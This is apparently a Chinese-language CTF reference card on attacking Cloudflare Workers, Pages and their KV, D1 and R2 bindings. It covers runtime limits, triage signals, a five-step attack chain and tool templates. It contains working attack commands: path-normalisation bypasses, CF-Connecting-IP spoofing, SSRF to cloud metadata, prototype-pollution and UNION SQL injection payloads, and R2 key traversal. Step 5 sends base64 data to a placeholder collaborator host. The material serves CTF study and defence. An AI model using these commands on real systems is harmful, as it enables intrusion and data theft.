---
title: "CTF Web - Cloudflare Workers 与边缘运行时"
categories: ["web"]
topics:
  - "Workers 运行时边界（无 eval、无 Node API、nodejs_compat）"
  - "fetch 子请求、服务绑定与出网面"
  - "KV/D1/R2/Cache 绑定的读写与注入"
  - "CF-Connecting-IP 与边缘头部信任链"
  - "路由/zone 匹配与路径规范化差异、wrangler tail 调试"
signals:
  - "响应头含 cf-ray、server: cloudflare、cf-cache-status"
  - "/cdn-cgi/trace 返回 fl= h= ip= colo= warp= 的纯文本"
  - "URL 形如 https://<name>.<subdomain>.workers.dev 或 *.pages.dev"
  - "仓库含 wrangler.toml 或 wrangler.jsonc，键含 kv_namespaces/d1_databases/r2_buckets"
  - "报错页含 Error 1101 或 Worker threw exception"
  - "请求头出现 CF-Connecting-IP、CF-IPCountry、CF-Visitor"
  - "代码里 eval/new Function 抛 EvalError，process/fs 未定义"
load_when: "目标在 Cloudflare 边缘（workers.dev/pages.dev/带 cf-ray）、有 wrangler 配置或 Worker 源码，需要判断运行时边界与绑定滥用时加载本文"
---

# CTF Web - Cloudflare Workers 与边缘运行时

> **适用版本**：Workers 运行时（workerd，compatibility_date 2021-11-01 起至 2025 年），wrangler 3.x/4.x，KV/D1/R2/Durable Objects 现行 GA 版本，Pages Functions
> **最后更新**：2026-12-13
> **覆盖**：运行时限制与兼容标志、fetch/服务绑定与 SSRF 边界、KV/D1/R2/Cache 注入、CF-Connecting-IP 信任链、路由与路径规范化、wrangler tail 观测
> **参考**：Cloudflare Workers Docs（Runtime APIs、Platform limits、Wrangler commands、KV/D1/R2）、Cloudflare 错误码文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**判据（看到 X 说明 Y）**

1. 响应头同时有 `cf-ray: <hex>-<colo>`、`server: cloudflare`、`cf-cache-status`，说明流量过 Cloudflare 边缘，`cf-ray` 后缀就是处理机房（如 `HKG`、`SJC`）。
2. `GET /cdn-cgi/trace` 返回 `fl=`、`h=`、`ip=`、`colo=`、`warp=` 的纯文本，说明 zone 在 Cloudflare 上且未被 Worker 路由接管；若返回自定义 404 则该路径被 Worker 拦截。
3. 域名形如 `<name>.<account>.workers.dev` 或 `<project>.pages.dev`，说明是 Workers/Pages 直接部署，绕过 DNS 也仍可达。
4. 报错页出现 `Error 1101`、`Worker threw exception`、`Script modified`，说明异常来自 Worker 脚本而非源站；1101 常伴随堆栈片段泄漏。
5. 返回 `Error 1019`/`1019: Worker exceeded CPU time` 说明命中了 CPU 上限，可用来反推套餐（免费 10 ms、付费默认 30 s）。
6. 环境变量注入值里能读到 `env.FLAG`、`env.KV`、`env.DB`、`env.BUCKET` 之类绑定名，说明代码以模块语法 `export default { fetch(request, env, ctx) }` 运行，`env` 就是全部绑定的入口。
7. 代码里 `eval("1")` 抛 `EvalError: Code generation from strings disallowed`，说明是部署态 Workers（本地 `wrangler dev` 可能允许），别在部署环境上试动态代码。
8. `process`、`require`、`fs`、`net` 未定义，但 `Buffer` 可用，说明开启了 `nodejs_compat` 的部分 polyfill 而非完整 Node。
9. 请求头里出现 `CF-Connecting-IP`、`CF-IPCountry`、`CF-Visitor: {"scheme":"https"}`，说明请求由边缘注入这些头后转发，源站若直连可达则这些头可被伪造。
10. 仓库有 `wrangler.toml`/`wrangler.jsonc`，且 `[vars]` 段是明文，说明非敏感配置与部分「以为很安全」的 key 会随仓库泄露；`wrangler secret` 写入的值则不会回显。

**决策（看到 X → 下一步）**

| 观测 | 下一步动作 |
| --- | --- |
| `workers.dev` 域名可直连 | 先打路径变体与 `/cdn-cgi/*`，确认路由接管范围，再判断是否有源站可回退 |
| 响应头有 `cf-ray` 但无 Worker 报错特征 | 可能是普通反代，转向源站指纹（`server`、`x-powered-by`）而不是 Worker 逻辑 |
| 拿到 Worker 源码（仓库/部署包） | 逐一列 `env.*` 绑定与 `fetch` 目标，重点看 `passThroughOnException` 与鉴权中间件顺序 |
| 代码里 `new URL(request.url).pathname` 做鉴权 | 立刻测 `/admin/../public`、`//admin`、`/%2e%2e/`、`--path-as-is` 直发 |
| 代码信任 `CF-Connecting-IP` 做白名单 | 找源站直连 IP 或其它未接管的子域，直接伪造该头 |
| 存在 KV/D1/R2 绑定 | 找拼进 key/SQL 的输入，KV 试前缀枚举，D1 试 UNION/布尔盲注，R2 试 key 穿越 |
| Worker 返回 `Set-Cookie` 且命中缓存 | 测 `Vary` 与缓存键，做跨用户缓存投毒 |
| 本地有 `wrangler.toml` | `wrangler tail` 挂实时日志，边打边看异常与 `console.log` 输出 |

**按序补测清单（命中即止）**

1. `curl -s https://<host>/cdn-cgi/trace` 确认 Cloudflare 与 colo，再看 `cf-ray` 是否每条请求都变（负载均衡判断）。
2. `curl --path-as-is -s -o /dev/null -w '%{http_code}' https://<host>/admin/../` 与 `//admin`，对比是否 200/403/404，判断路径规范化在谁那一层做。
3. `curl -s -H 'CF-Connecting-IP: 127.0.0.1' https://<host>/admin` 看是否有 IP 白名单绕过；同时找源站 IP 直连重试。
4. 触发异常（超长 URL、非法 JSON、非 UTF-8 body）看是否返回 1101 带堆栈，确认是否泄漏源码路径与绑定名。
5. 看 `Set-Cookie` 与 `cf-cache-status: HIT`，确认缓存键是否包含 Cookie/Authorization，判断投毒可行性。
6. 若是 `*.pages.dev`，查 `_headers`/`_redirects` 与 `functions/` 目录约定，Pages Functions 的路由规则与 Workers 的 `routes` 不同。

## 核心知识点

### 运行时边界：V8 isolate、禁用 eval、nodejs_compat

- Workers 跑在 V8 isolate 而非容器：无进程、无文件系统、无原始 socket（仅 `connect()` 出站 TCP），每个 isolate 内存上限 128 MB。
- 部署态禁用字符串代码生成：`eval`、`new Function`、`setTimeout("code")` 均抛 `EvalError`；这是与 Node 沙箱（vm2、isolated-vm）最大的不同，别再找 `Function` 逃逸。
- `WebAssembly` 可用（`WebAssembly.instantiate` 编译二进制），是「部署态执行任意计算」的唯一合规路径；WASM 内存同样受 128 MB 限制。
- `nodejs_compat`（及 `nodejs_compat_v2`）按 `compatibility_date` 提供 `process`、`Buffer`、`AsyncLocalStorage`、部分 `node:*` 模块的 polyfill；`node:fs`、`node:net`、`node:child_process` 仍是空实现或直接抛错。
- `process.env` 只在开启兼容后存在，且只含少量变量；真正的配置来自函数参数 `env`（绑定），两者不要混。
- 脚本大小：免费 1 MiB、付费 10 MiB（压缩后）；启动时间上限 400 ms，模块顶层做重活会直接 1101。
- CPU 时间：免费 10 ms/请求，付费默认 30 s（可配置，2024 后付费上限提高到 5 分钟）；等待 I/O 不计 CPU，所以 `await fetch` 循环不受 10 ms 限制。
- `compatibility_date` 会改变行为（URL 解析、`nodejs_compat` 默认值、`crypto` 语义），CTF 里读 `wrangler.toml` 的日期比读代码更能解释「为什么不按预期工作」。
- `ctx.waitUntil(promise)` 允许响应返回后继续执行（不延长计费但受 CPU 限制），是「响应已发、后置动作仍在跑」的竞态来源。
- `ctx.passThroughOnException()` 让未捕获异常时回退到源站；若源站校验更弱，主动制造异常即可绕过 Worker 的鉴权。
- `HTMLRewriter` 是流式改写，回调里 `element.getAttribute()`/`setInnerContent()` 的时机与整页解析不同，用它做净化容易出现「流式未命中、浏览器仍执行」的 mXSS。
- `Response`/`Request` 的 `body` 是 `ReadableStream`，只能用一次；`request.clone()` 或 `tee()` 后才能既读又转发，忘记克隆会导致下游收到空 body。

### 请求对象与 Cloudflare 注入的头部/字段

- `request.cf` 是平台注入的只读对象：`colo`、`country`、`city`、`asn`、`asOrganization`、`continent`、`latitude`、`longitude`、`tlsVersion`、`tlsCipher`、`httpProtocol`、`clientTcpRtt`、`requestPriority`、`botManagement.score`。
- `CF-Connecting-IP` 由边缘写入真实客户端 IP；`X-Forwarded-For` 是追加链，客户端可预置首段。只取 `X-Forwarded-For.split(",")[0]` 做白名单等于没做。
- `CF-IPCountry` 是 ISO 国家码，`CF-IPCountry: XX` 表示未知（Tor/VPN 常见），基于国家做风控时可被代理绕过。
- `CF-Visitor: {"scheme":"https"}` 表示客户端到边缘的协议；`CF-Worker` 表示请求由另一个 Worker 的服务绑定发起（可据此区分内外调用）。
- `CDN-Loop` 用于检测回环，Worker 里 `fetch` 自己的路由会触发 `1019` 或 `522`，构造 SSRF 时要避开自身域名。
- `True-Client-IP` 仅 Enterprise 可用，普通站点不认；把 `True-Client-IP` 当鉴权依据是常见误配。
- `cf-ray` 格式 `<16hex>-<colo>`，可用来关联同一请求在边缘与源站日志中的记录。
- `request.url` 已是规范化后的绝对 URL（`new URL()` 会折叠 `.`/`..` 段），而 `request.headers` 里的 `Host` 可能与 URL 主机不一致（尤其自定义域 + Workers 路由）。
- `request.method` 对 `HEAD` 的处理：返回 body 会被边缘丢弃但仍计入流量；`OPTIONS` 常被 CORS 中间件短路，鉴权中间件若放在其后就被跳过。
- `env.ASSETS.fetch(request)`（静态资源绑定）与 `env.SERVICE.fetch(request)`（服务绑定）是**绕过公网路由**的内部调用，`CF-Worker` 头与 `request.cf.colo` 在这些调用里可能与外部请求不同。

```javascript
// 观察边缘注入的字段：把 cf 对象与关键头打回响应
export default {
  async fetch(request, env, ctx) {
    const info = {
      url: request.url,
      method: request.method,
      cf: request.cf,
      headers: Object.fromEntries(request.headers),
    };
    return new Response(JSON.stringify(info, null, 2), {
      headers: { "content-type": "application/json" },
    });
  },
};
```

### 子请求、服务绑定与出网边界

- 单次请求的子请求上限：免费 50、付费 1000；同一时刻最多 6 个并发连接，串行 `await` 循环容易在免费套餐先撞 CPU 上限。
- `fetch` 默认跟随重定向（`redirect: "follow"`），最多 20 次；跨域重定向会带上原始 `Authorization` 之外的凭据行为需实测，写 SSRF 时优先 `redirect: "manual"` 观察跳转链。
- `fetch(url, { cf: { resolveOverride: "1.2.3.4", cacheTtl: 0, scrapeShield: false } })` 可强制解析到指定 IP——代码若把用户输入塞进 `resolveOverride`，就是直连内网的 SSRF 原语。
- `fetch` 的出网由 Cloudflare 解析与出口，`127.0.0.1`、`169.254.169.254`、`10.0.0.0/8` 的返回取决于边缘策略与目标是否存在；必须实测（超时/522/实际响应三种结果含义不同），不要假设「Workers 不能打内网」。
- 服务绑定 `env.SERVICE.fetch(req)` 直接进目标 Worker，不经公网、不经该 Worker 的 `routes`，也不自动带鉴权；目标 Worker 若只信任「来自内部」就形成混淆代理。
- `env.ASSETS.fetch()` 同理可读静态资源，若静态目录里有 `_headers`/`_redirects` 之外的上传残留（如 `.map`、`.git`），可直接取源码。
- Durable Object 的 `stub.fetch()` 也是内部调用，跨对象调用不受子请求限额约束，但每个对象单线程执行，构造长任务可阻塞该对象。
- `cache.put`/`caches.default` 的 `fetch` 不走子请求计数（命中缓存时），但 `cache.match` 未命中会回源，仍是子请求。
- 出网被策略拦截时表现为 `522`/`523`/`1019` 或直接 `TypeError: fetch failed`，与目标真实响应要区分开。

### KV / D1 / R2 的读写语义与注入面

- KV 最终一致：写入后全球传播最长约 60 s，同 colo 读己之写可能命中旧值；CTF 里「写进去读不到」多半不是权限问题。
- KV 单值上限 25 MiB、key 上限 512 字节，`get(key, {type})` 支持 `text`/`json`/`arrayBuffer`/`stream`；`list({prefix, cursor, limit})` 可枚举，`limit` 最大 1000。
- KV 的 key 是用户可控字符串时，`prefix` 枚举能跨租户读数据；若 key 由 `user.id + ":" + name` 拼接，改分隔符或大小写即可越权。
- D1 是 SQLite：`env.DB.prepare(sql).bind(a, b).all()`，`bind` 是参数化，安全；字符串拼接进 `prepare` 则是注入。
- D1 的 `prepare` 只接受**单条语句**，堆叠注入（`; DROP`）会被拒绝，但 `UNION SELECT`、布尔盲注、`sqlite_master` 枚举都有效。
- `env.DB.exec()` 支持多语句且不参数化，通常只在迁移脚本里用；代码里出现 `exec` + 用户输入就是高危。
- D1 结果 `results` 是数组，`meta` 含 `duration`、`rows_read`、`rows_written`，可用来做布尔/时间盲注的判据。
- R2 是 S3 兼容对象存储：`env.BUCKET.get(key)` 返回 `R2ObjectBody`（`body` 流），`put(key, value)`、`list({prefix})`、`delete`；`put` 直接接受 `request.body` 时要注意覆盖同名对象。
- R2 key 可含 `/` 与 `..`，代码若用 key 拼本地路径或再拼 URL，穿越与 SSRF 同时成立；`list` 的 `prefix` 同样可枚举全桶。
- Cache API 的键默认是 URL（含 query），**不含** Cookie/Authorization；只有响应带 `Vary` 才会区分。缓存鉴权页面等于给所有人发同一份。
- `cache.put` 要求响应可缓存（带 `Cache-Control` 且非 `Set-Cookie` 会被拒或忽略），否则抛 `TypeError: Cannot cache response with Set-Cookie`。
- Durable Object 的 `storage.put/get` 是事务性的，`idFromName(name)` 对同名输入稳定——租户名可预测就能枚举他人 DO。

```bash
# 用 wrangler 直接打绑定：KV 枚举、D1 查询、R2 列桶
npx wrangler kv key list --binding=KV --prefix="user:" --remote
npx wrangler d1 execute DB --remote --command "select name,sql from sqlite_master"
npx wrangler r2 object get BUCKET/flag.txt --file=/tmp/flag.txt --remote
```

### 路由、zone 与路径规范化差异

- 路由在 `wrangler.toml` 里写作 `routes = [{ pattern = "example.com/api/*", zone_name = "example.com" }]`，也可用 `custom_domain`；一个 zone 可有多个 Worker，按匹配**具体度**选最长的模式。
- `workers.dev` 子域由 `workers_dev = true` 控制；关闭后仍可能通过 `*.workers.dev` 访问旧部署，是常见的「以为下线了」的入口。
- Pages 的路由来自文件系统：`functions/api/[[path]].js` 匹配 `/api/*`，`_routes.json` 控制哪些路径交给 Functions，其余走静态资源；这套规则与 Workers 的 `routes` 语义不同。
- Cloudflare 的路径匹配不做「解码后规范化」：`/%2e%2e/admin`、`//admin`、`/admin/..%2f` 在边缘路由与 Worker 内 `new URL().pathname` 之间可能得出不同结果，鉴权写在 Worker 里就有差分。
- `new URL("https://x/admin/../public").pathname` 得到 `/public`（已折叠），而某些源站/Nginx 会先 301 再处理；「Worker 校验 `/admin`、源站最终执行 `/admin`」这类差异就是绕过点。
- 大小写：路由匹配对主机名不敏感、对路径敏感；源站（Windows/IIS）对路径不敏感，`/Admin` 可绕过 Worker 的 `/admin` 规则。
- 尾斜杠：`/admin` 与 `/admin/` 可能落到不同 Worker/不同路由；`/admin/.`、`/admin/%2e` 也常被忽略。
- `zone` 与 `account` 决定绑定可见性：同一账号内的 Worker 可通过服务绑定互调，跨账号只能走公网。
- `workers.dev` 的 TLS 与 `custom_domain` 的证书独立，`http://` 到 `https://` 的跳转若在 Worker 里做，注意 `CF-Visitor` 判断而非 `X-Forwarded-Proto`。
- 自定义域 + `routes` 同时存在时，请求可能同时命中两条规则，`env` 里的绑定以实际执行的 Worker 为准。

```bash
# 路径规范化差分：--path-as-is 阻止 curl 自己折叠 ..，才测得到边缘行为
for p in "/admin" "/admin/" "//admin" "/admin/../public" "/%2e%2e/admin" "/Admin"; do
  printf '%-22s ' "$p"
  curl --path-as-is -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://target$p"
done
```

### 调试与观测：wrangler tail、日志与错误码

- `wrangler tail <worker>` 实时拉取生产日志（WebSocket），`--format json` 输出结构化行，`--status error` 只看异常，`--search` 过滤关键字。
- 日志里能看到 `console.log` 的对象、未捕获异常堆栈、`env` 绑定名（不是值），是判断代码路径最快的工具。
- `wrangler dev` 本地跑 workerd，默认允许 `eval` 等本地宽松行为；`--remote` 才连真实边缘，调试差异时要注明用的是哪种。
- `wrangler deploy --dry-run --outdir dist` 产出打包结果，可直接读最终 bundle 找绑定名、路由与残留的 sourcemap。
- 错误码语义：`1101` 脚本抛异常、`1019` compute 错误（CPU 超限或回环）、`1020` 防火墙拦截、`521` 源站拒绝连接、`522` 源站连接超时、`523` 源站不可达、`524` 源站响应超时。
- `cf-cache-status` 取值 `HIT`/`MISS`/`BYPASS`/`EXPIRED`/`DYNAMIC`，配合 `age` 头可判断响应是否来自边缘缓存（投毒成功的直接证据）。
- `/cdn-cgi/trace` 未接管时可读 `ip=`（边缘看到的客户端 IP）、`colo=`、`loc=`、`tls=`，是确认「请求确实到 Cloudflare」的最短路径。
- `wrangler secret list` 只列名字不回显值；泄露 `CLOUDFLARE_API_TOKEN` 后可用 `wrangler secret put` 覆盖线上 secret，属于供应链级破坏。
- Pages 的构建日志在 dashboard 的 Deployments 里，构建期环境变量（`NPM_TOKEN` 等）常被打进 bundle 或日志。

## 攻击链与解题流程

### Step 1：确认边缘形态与可达面

**目的**：判断是 Workers、Pages 还是普通 Cloudflare 反代，拿到 zone 与路由接管范围。

**命令**：`curl -s https://<host>/cdn-cgi/trace; curl -sI https://<host> | grep -Ei 'cf-ray|server|cf-cache-status'; dig +short <host> | head`

**失败分支**：`/cdn-cgi/trace` 返回自定义 404 说明被 Worker 全量接管，改用 `cf-ray` 与 1101 报错页判定；若 `server` 不是 cloudflare，说明只是 DNS 托管，转向源站直接打。

### Step 2：摸清鉴权与路由的边界

**目的**：找出 Worker 的鉴权中间件覆盖哪些路径、源站是否可直连回退。

**命令**：`for p in / /admin /admin/ //admin /admin/../public /%2e%2e/admin /Admin; do printf '%-20s ' "$p"; curl --path-as-is -s -o /dev/null -w '%{http_code}\n' "https://<host>$p"; done`

**失败分支**：全部 200 时说明无差别放行，改测 `POST`/`OPTIONS`/`HEAD` 与 `Content-Type` 差异；出现 403 且带 Cloudflare 页面时，试 `ctx.passThroughOnException` 触发异常回源，或用源站 IP + 伪造 `CF-Connecting-IP` 直连。

### Step 3：定位注入点

**目的**：找到用户输入进入 `fetch`、KV key、D1 SQL、HTMLRewriter、缓存键的路径。

**命令**：`curl --path-as-is -s "https://<host>/api?u=http://169.254.169.254/latest/meta-data/"; curl -s -X POST https://<host>/api -H 'content-type: application/json' -d '{"__proto__":{"isAdmin":true}}'`

**失败分支**：无回显时用布尔差分（`?debug=1` 与 `?debug=0` 的响应长度差）、盲 SSRF（Collaborator/DNS）、时间差（D1 里 `randomblob(1e8)`）；JSON 污染无效则改试 `constructor.prototype` 与数组下标注入。

### Step 4：读绑定拿 flag

**目的**：用注入点读 `env.FLAG`、KV 值、D1 表、R2 对象，或借服务绑定打到内部 Worker。

**命令**：`curl -s "https://<host>/api/kv?key=flag"; curl -s "https://<host>/api/db?id=1%20UNION%20SELECT%201,flag,3%20FROM%20secrets"; curl -s "https://<host>/api/file?key=../../flag.txt"`

**失败分支**：KV 前缀被限制时用 `list` 的 `prefix=""` 全量枚举；D1 列数不匹配时用 `ORDER BY` 递增猜列；R2 key 被规范化时试 `%2e%2e%2f` 与绝对 key。

### Step 5：外带与持久化

**目的**：稳定取回数据；若需要持久，利用缓存投毒或 KV 写入影响后续请求。

**命令**：`curl -s "https://<host>/api?url=https://<collab>/?d=$(echo -n FLAG | base64 -w0)"; curl -s -D - "https://<host>/admin" | grep -i 'cf-cache-status\|age'`

**失败分支**：出网被封时把数据写进 KV 再经公开读接口取回；缓存投毒需确认 `Vary` 缺失且响应可缓存，命中标志是第二次请求 `cf-cache-status: HIT` 且 body 为你注入的内容。

## 常见变体与绕过

- **路径规范化差分**：边缘按原始路径匹配、Worker 内 `new URL()` 折叠 `..`，鉴权判断与实际路由错位；判据是 `--path-as-is` 下 `/admin/../public` 返回 200 而 `/public` 也 200。
- **`passThroughOnException` 回源**：制造未捕获异常让请求落到源站，源站鉴权更弱；判据是响应头从 Worker 特有的 `cf-cache-status` 变成源站 `server` 头。
- **`CF-Connecting-IP` 伪造**：源站可直连且信任该头做 IP 白名单；判据是带上 `CF-Connecting-IP: 127.0.0.1` 与不带时状态码不同。
- **缓存键缺失 `Vary`**：鉴权页被缓存后发给匿名用户；判据是匿名请求返回 `cf-cache-status: HIT` 且 body 含他人邮箱。
- **JSON 原型污染 → `fetch` 目标**：`__proto__` 被 `Object.assign` 合进配置对象，`cfg.url` 变成内网地址；判据是 SSRF 命中 Collaborator 且响应回显内网内容。
- **KV 前缀枚举**：`list({prefix})` 的 prefix 来自用户输入，`prefix=""` 拉全量 key；判据是返回的 key 列表跨租户。
- **D1 单语句注入**：字符串拼接进 `prepare`，堆叠被拦但 `UNION` 可用；判据是 `?id=0 UNION SELECT 1,flag,3` 回显 flag。
- **R2 key 穿越**：key 未规范化，`../` 读到其它对象；判据是 `GET /api/file?key=../../flag.txt` 返回非预期对象。
- **服务绑定直连**：`env.SERVICE.fetch()` 跳过目标 Worker 的 routes 与鉴权；判据是内部 `/admin` 在公网 403、经绑定 200。
- **`eval` 替代执行**：部署禁用 `eval`，但 `WebAssembly.instantiate` 可跑任意逻辑；判据是 `new Function` 报 EvalError 而 WASM 正常执行。
- **`wrangler.toml [vars]` 明文泄露**：仓库公开时 `[vars]` 里的 key 直接可见；判据是 `env.FLAG` 与 `[vars]` 中同名键完全一致。
- **Pages 的 `_routes.json` 过滤**：`include`/`exclude` 写错导致 API 路径落到静态资源；判据是 `/api/x` 返回 `index.html` 而非 JSON。
- **1101 堆栈泄漏**：未捕获异常返回带文件路径的错误页；判据是页面出现 `worker.js:12` 与绑定名。

## 工具与脚本模板

- `wrangler tail <worker> --format json --status error`：实时生产日志，定位异常与代码路径。
- `wrangler dev --remote`：连真实边缘调试，验证 `eval` 禁用与绑定行为（本地 `wrangler dev` 会宽松）。
- `wrangler deploy --dry-run --outdir dist`：产出最终 bundle，读绑定名、路由与残留 sourcemap。
- `wrangler kv key list --binding=KV --prefix="" --remote`：枚举 KV，定位跨租户 key。
- `wrangler d1 execute DB --remote --command "select ... from sqlite_master"`：直连 D1 验证注入与库结构。
- `wrangler r2 object get BUCKET/<key> --file=out --remote`：读 R2 对象，验证 key 穿越。
- `curl --path-as-is`：阻止客户端折叠 `..`，是测边缘路由差分的前提参数。
- `curl -s https://<host>/cdn-cgi/trace`：确认 Cloudflare、colo 与客户端 IP，判断接管范围。
- `curl -sI -H 'CF-Connecting-IP: 127.0.0.1' https://<origin-ip>/`：绕过 Cloudflare 直连源站测头信任。
- `miniflare`：本地模拟 KV/D1/R2/Cache 绑定，离线复现 Workers 行为。
- `workerd`（`npx workerd serve`）：直接跑 workerd，验证与线上一致的运行时限制。
- `nuclei -t http/misconfiguration/cloudflare -u https://<host>`：批量查 Cloudflare 暴露面与常见配置错误。
- `mitmproxy`：拦截 `*.workers.dev` 的请求，观察 Worker 注入头与缓存行为。

```python
# 依赖标准库：用 http.client 发原始路径，绕开 requests 的路径规范化
import http.client, ssl, sys

HOST = sys.argv[1]
PATHS = ["/admin", "/admin/", "//admin", "/admin/../public", "/%2e%2e/admin", "/Admin"]

for p in PATHS:
    ctx = ssl.create_default_context()
    conn = http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=10)
    conn.putrequest("GET", p, skip_host=False, skip_accept_encoding=True)
    conn.putheader("User-Agent", "probe/1.0")
    conn.putheader("CF-Connecting-IP", "127.0.0.1")
    conn.endheaders()
    r = conn.getresponse()
    body = r.read(120).decode("utf-8", "replace").replace("\n", " ")
    print(f"{r.status:<4} {p:<20} {body[:80]}")
    conn.close()
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 请求 522/523 而不是业务响应 | Worker 内 `fetch` 目标不可达或回环（1019） | 先确认目标在 Worker 视角可达，再用 `redirect: "manual"` 与超时区分「拒绝」与「超时」 |
| 写进 KV 立刻读不到 | KV 最终一致，全球传播最长约 60 s | 同 colo 重试或改读 D1；不要把「读不到」当成写入失败 |
| `new Function` 报 EvalError | 部署态禁用字符串代码生成 | 改用 WASM 或纯数据驱动，别找 `Function` 逃逸 |
| 本地 `wrangler dev` 能 eval，线上不行 | 本地 workerd 宽松、`compatibility_date` 不同 | 以 `--remote` 或线上 1101 报错为准 |
| `cache.put` 抛 `Cannot cache response with Set-Cookie` | 响应带 `Set-Cookie` 或无可缓存头 | 去掉 `Set-Cookie`、补 `Cache-Control: public, max-age=` |
| D1 `prepare` 执行多条语句报错 | D1 只允许单条语句 | 用 `UNION`/子查询替代堆叠，或分多次请求 |
| 伪造 `CF-Connecting-IP` 无效 | 请求仍经边缘，Cloudflare 会覆盖该头 | 必须先拿到源站真实 IP 直连，再伪造 |
| Pages 的 `/api/x` 返回 HTML | `_routes.json` 未包含该路径，落到静态资源 | 检查 `include`/`exclude` 与 `functions/` 目录结构 |

**验证（满足才算）**

1. 验证边缘接管：`/cdn-cgi/trace` 返回自定义 404 或 `cf-ray` 稳定存在，且 1101 报错页来自 Worker，才算确认路由被接管。
2. 验证路径绕过：同一资源在 `--path-as-is` 的两种写法下返回不同状态码（如 403 与 200），且 200 的 body 含受保护数据，才算成立。
3. 验证 CF 头信任：直连源站 IP 且带 `CF-Connecting-IP: 127.0.0.1` 时返回管理页，去掉该头返回 403，才算可伪造。
4. 验证 KV 越权：`list` 返回的 key 里出现不属于当前租户的前缀，且用该 key `get` 到内容，才算跨租户读取。
5. 验证 D1 注入：`UNION SELECT` 的列数与类型对齐后回显目标表字段，布尔/时间盲注需两次对照请求的稳定差异。
6. 验证缓存投毒：第二次匿名请求 `cf-cache-status: HIT` 且响应体含你注入的标记字符串，才算投毒成功。

## 进阶方向

- 系统测路径规范化：对 `/%2e%2e/`、`/..%2f`、`/%252e%252e/`、`/admin/.`、`/admin%00` 与反斜杠变体做矩阵，记录边缘路由、Worker `URL`、源站三层各自的结果。
- 研究 `resolveOverride` 的 SSRF 边界：在自建 Worker 里把用户输入塞进 `cf.resolveOverride`，测试对 `169.254.169.254`、`127.0.0.1`、RFC1918 的实际返回，形成可复现结论。
- 验证服务绑定的鉴权缺口：构造 `env.SERVICE.fetch()` 与公网请求两条路径，对比目标 Worker 看到的 `CF-Worker`、`request.cf` 与 `Authorization` 差异。
- 分析 Cache API 的键与 `Vary` 组合：对同一 URL 分别带/不带 Cookie、`Accept-Encoding`、`Origin`，统计 `cf-cache-status` 与返回体，找出可投毒的键维度。
- 研究 `HTMLRewriter` 的流式净化绕过：构造分块到达的 `<scr`+`ipt>` 与命名空间 SVG，观察净化后浏览器是否仍执行。
- 测 Durable Object 的 ID 可预测性：`idFromName` 用租户名生成时枚举常见命名，验证能否直接读他人对象存储。
- 对比 `nodejs_compat` 版本差异：同一段 `Buffer`/`process.env` 代码在 `compatibility_date` 前后行为变化，定位 polyfill 的注入点。
- 追踪 Cloudflare 错误码与套餐关系：用 CPU 密集请求测 1019 的触发阈值，反推目标账号套餐与限额。

## 参考来源

- Cloudflare Workers Docs，Runtime APIs：<https://developers.cloudflare.com/workers/runtime-apis/>（访问于 2026-12-13）
- Cloudflare Workers Docs，Platform limits：<https://developers.cloudflare.com/workers/platform/limits/>（访问于 2026-12-13）
- Cloudflare Workers Docs，Request（`request.cf` 与头部）：<https://developers.cloudflare.com/workers/runtime-apis/request/>（访问于 2026-12-13）
- Cloudflare Workers Docs，Wrangler commands：<https://developers.cloudflare.com/workers/wrangler/commands/>（访问于 2026-12-13）
- Cloudflare Workers Docs，Routes and domains：<https://developers.cloudflare.com/workers/configuration/routing/routes/>（访问于 2026-12-13）
- Cloudflare Workers Docs，Real-time logs（`wrangler tail`）：<https://developers.cloudflare.com/workers/observability/logs/real-time-logs/>（访问于 2026-12-13）
- Cloudflare KV Docs：<https://developers.cloudflare.com/kv/>（访问于 2026-12-13）
- Cloudflare D1 Docs：<https://developers.cloudflare.com/d1/>（访问于 2026-12-13）
- Cloudflare R2 Docs：<https://developers.cloudflare.com/r2/>（访问于 2026-12-13）
